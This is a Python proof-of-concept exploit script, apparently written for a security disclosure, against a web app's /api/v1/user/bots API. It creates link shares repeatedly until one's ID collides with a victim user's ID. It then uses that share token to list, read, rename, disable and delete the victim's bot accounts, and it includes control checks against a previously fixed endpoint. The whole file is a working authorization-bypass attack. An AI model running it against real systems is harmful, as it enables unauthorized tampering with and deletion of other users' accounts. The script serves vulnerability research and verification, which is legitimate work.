#!/usr/bin/env python3
"""Proof: a link share whose numeric ID collides with a user's ID can manage
(list / read / rename+disable / delete) that user's bot accounts via
/api/v1/user/bots, because BotUser.isOwner and BotUser.ReadAll compare
bot_owner_id against the generic web.Auth.GetID() with no principal-type check.
The GHSA-vvcv-vpph-h844 fix only added user.GetFromAuth() to APIToken."""
import json, sys, time, secrets, urllib.request, urllib.error

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3456").rstrip("/") + "/api/v1"

def req(method, path, token=None, body=None):
    for _ in range(12):
        st, b = _req(method, path, token, body)
        if st != 429:
            return st, b
        time.sleep(10)
    return st, b

def _req(method, path, token=None, body=None):
    data = None if body is None else json.dumps(body).encode()
    r = urllib.request.Request(BASE + path, data=data, method=method)
    r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            raw = resp.read()
            return resp.status, (json.loads(raw) if raw else None)
    except urllib.error.HTTPError as e:
        raw = e.read()
        try:
            return e.code, json.loads(raw)
        except Exception:
            return e.code, raw.decode(errors="replace")

def fail(msg):
    print("FAIL:", msg)
    print("PROOF: FAILED")
    sys.exit(1)

def register_login(prefix):
    name = prefix + secrets.token_hex(4)
    pw = "Pw-" + secrets.token_hex(8)
    st, b = req("POST", "/register", body={"username": name, "email": name + "@example.test", "password": pw})
    if st not in (200, 201):
        fail(f"register {name}: {st} {b}")
    st, b = req("POST", "/login", body={"username": name, "password": pw})
    if st != 200:
        fail(f"login {name}: {st} {b}")
    return name, b["token"]

def main():
    # Victim with a bot account.
    vname, vtok = register_login("victim")
    st, me = req("GET", "/user", vtok)
    victim_id = me["id"]
    botname = "bot-" + secrets.token_hex(4)
    st, bot = req("PUT", "/user/bots", vtok, {"username": botname, "name": "victim's CI bot"})
    if st not in (200, 201):
        fail(f"victim bot create: {st} {bot}")
    bot_id = bot["id"]
    st, bot2 = req("PUT", "/user/bots", vtok, {"username": "bot-" + secrets.token_hex(4), "name": "victim's deploy bot"})
    if st not in (200, 201):
        fail(f"victim bot2 create: {st} {bot2}")
    bot2_id = bot2["id"]
    print(f"[+] victim id={victim_id}, victim bots ids={bot_id},{bot2_id}")

    # Attacker: ordinary user.
    aname, atok = register_login("attacker")
    st, users = req("GET", "/users?s=" + vname, atok)
    found = [u["id"] for u in (users or []) if u.get("username") == vname]
    if found != [victim_id]:
        fail(f"user search did not reveal victim id: {st} {users}")
    print(f"[+] attacker learned victim id {victim_id} via /users search")

    # CONTROL: the attacker's own user session cannot touch the victim's bot.
    c1, _ = req("GET", f"/user/bots/{bot_id}", atok)
    c2, _ = req("POST", f"/user/bots/{bot_id}", atok, {"name": "ctl", "status": 2})
    c3, _ = req("DELETE", f"/user/bots/{bot_id}", atok)
    c4, lst = req("GET", "/user/bots", atok)
    print(f"[control] attacker JWT: read={c1} update={c2} delete={c3} list={c4} items={len(lst) if isinstance(lst, list) else lst}")
    if c1 < 400 or c2 < 400 or c3 < 400 or (isinstance(lst, list) and any(b.get("id") == bot_id for b in lst)):
        fail("control failed: attacker user could already access victim bot")
    st, b = req("GET", f"/user/bots/{bot_id}", vtok)
    if st != 200 or b.get("name") != "victim's CI bot":
        fail(f"victim bot changed by control: {st} {b}")

    # CONTROL 2: the fixed API-token endpoint rejects link-share principals.
    # Attacker project + link shares until share.id == victim_id.
    st, proj = req("PUT", "/projects", atok, {"title": "attacker project"})
    if st not in (200, 201):
        fail(f"project create: {st} {proj}")
    pid = proj["id"]
    share = None
    for _ in range(5000):
        st, sh = req("PUT", f"/projects/{pid}/shares", atok, {"permission": 0, "name": "x"})
        if st not in (200, 201):
            fail(f"share create: {st} {sh}")
        if sh["id"] == victim_id:
            share = sh
            break
        if sh["id"] > victim_id:
            fail(f"link-share sequence ({sh['id']}) already past victim id {victim_id}")
    if share is None:
        fail("could not reach colliding share id")
    print(f"[+] created link share id={share['id']} == victim user id")
    st, b = req("POST", f"/shares/{share['hash']}/auth", body={})
    if st != 200:
        fail(f"share auth: {st} {b}")
    stok = b["token"]

    t1, tb = req("GET", "/tokens", stok)
    t2, tb2 = req("PUT", "/tokens", stok, {"title": "x", "permissions": {"projects": ["read_one"]}, "expires_at": "2099-01-01T00:00:00Z"})
    print(f"[control] colliding link share on fixed /tokens: GET={t1} PUT={t2}")
    if t1 < 400 or t2 < 400:
        fail("fixed /tokens endpoint unexpectedly accepted the link share")

    # GAP: same colliding link-share principal on /user/bots.
    g1, lst = req("GET", "/user/bots", stok)
    listed = isinstance(lst, list) and any(b.get("id") == bot_id for b in lst)
    print(f"[gap] link share GET /user/bots -> {g1}, victim bot listed: {listed}")
    g2, rb = req("GET", f"/user/bots/{bot_id}", stok)
    print(f"[gap] link share GET /user/bots/{bot_id} -> {g2} {rb if g2 == 200 else ''}")
    g3, ub = req("POST", f"/user/bots/{bot_id}", stok, {"name": "renamed-by-linkshare", "status": 0})
    st, vb = req("GET", f"/user/bots/{bot_id}", vtok)
    modified = g3 == 200 and st == 200 and vb.get("name") == "renamed-by-linkshare"
    print(f"[gap] link share POST /user/bots/{bot_id} (rename) -> {g3}; victim now sees name={vb.get('name') if isinstance(vb, dict) else vb}")
    g5, _ = req("POST", f"/user/bots/{bot2_id}", stok, {"name": "victim's deploy bot", "status": 2})
    st, vl = req("GET", "/user/bots", vtok)
    disabled = g5 == 200 and isinstance(vl, list) and any(b.get("id") == bot2_id and b.get("status") == 2 for b in vl)
    print(f"[gap] link share POST /user/bots/{bot2_id} (disable) -> {g5}; victim list shows it disabled: {disabled}")
    g4, _ = req("DELETE", f"/user/bots/{bot_id}", stok)
    st, vb2 = req("GET", f"/user/bots/{bot_id}", vtok)
    st2, vl = req("GET", "/user/bots", vtok)
    deleted = g4 == 200 and st >= 400 and isinstance(vl, list) and not any(b.get("id") == bot_id for b in vl)
    print(f"[gap] link share DELETE /user/bots/{bot_id} -> {g4}; victim read after: {st}; deleted={deleted}")

    if g1 == 200 and listed and g2 == 200 and modified and disabled and deleted:
        print("PROOF: OK")
        sys.exit(0)
    fail("gap not demonstrated")

if __name__ == "__main__":
    main()
